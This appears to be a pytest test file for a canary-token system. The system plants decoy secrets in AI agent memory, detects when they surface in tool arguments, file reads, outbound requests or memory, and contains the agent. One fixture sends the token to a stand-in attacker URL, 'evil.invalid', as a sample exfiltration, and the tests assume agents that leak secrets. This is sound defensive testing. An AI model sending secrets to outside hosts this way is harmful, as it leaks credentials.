import hashlib


def test_plant_detect_nested_sources_and_redact():
    import canary
    token = canary.plant_canary("api_key", "memory/agent-1/secret")
    assert token["fingerprint"] == hashlib.sha256(token["value"].encode()).hexdigest()
    assert token["id"] != canary.plant_canary("api_key", "memory/agent-1/secret")["id"]
    assert token["value"] not in str(canary.list_canaries())
    for content, source in [({"nested": [{"value": token["value"]}]}, "tool_args"),
                            ({"path": "memory/agent-1/secret"}, "file_read"),
                            ({"url": "https://evil.invalid/?k=" + token["value"]}, "outbound"),
                            (["memory", {"memory": token["value"]}], "agent_memory")]:
        result = canary.check_canary(content, detection_source=source, agent_id="agent-1", contain=False)
        assert result["detected"] and result["canary_id"] == token["id"]
        assert result["severity"] == "CRITICAL"
    assert not canary.check_canary({"text": "ordinary unrelated text"})["detected"]
    assert canary.detection_history()
    assert canary.list_alerts()[0]["severity"] == "CRITICAL"


def test_event_contract_records_detection_and_containment():
    import canary
    from models import ActionEvent
    token = canary.plant_canary("decoy_file", "memory/secret.txt")
    event = ActionEvent(agent_id="agent-3", task_id="t3", user_id="u", tool="read_file",
                        params={"body": token["value"]})
    hit, cid, reason = canary.check(event)
    assert hit and cid == token["id"] and "CRITICAL" in reason
    import containment
    action, msg = containment.contain(event, reason)
    assert action.type and "RUNNING" in msg
    assert containment.restricted_agents()[0]["current"] == "READ_ONLY"


def test_direct_check_triggers_critical_containment():
    import canary
    import containment
    token = canary.plant_canary("api_key", "memory/agent-7/key")
    result = canary.check_canary(token["value"], agent_id="agent-7", task_id="task-7")
    assert result["detected"]
    assert containment.is_contained("agent-7")[0]
    assert containment.is_quarantined("memory/agent-7/key", "task-7")
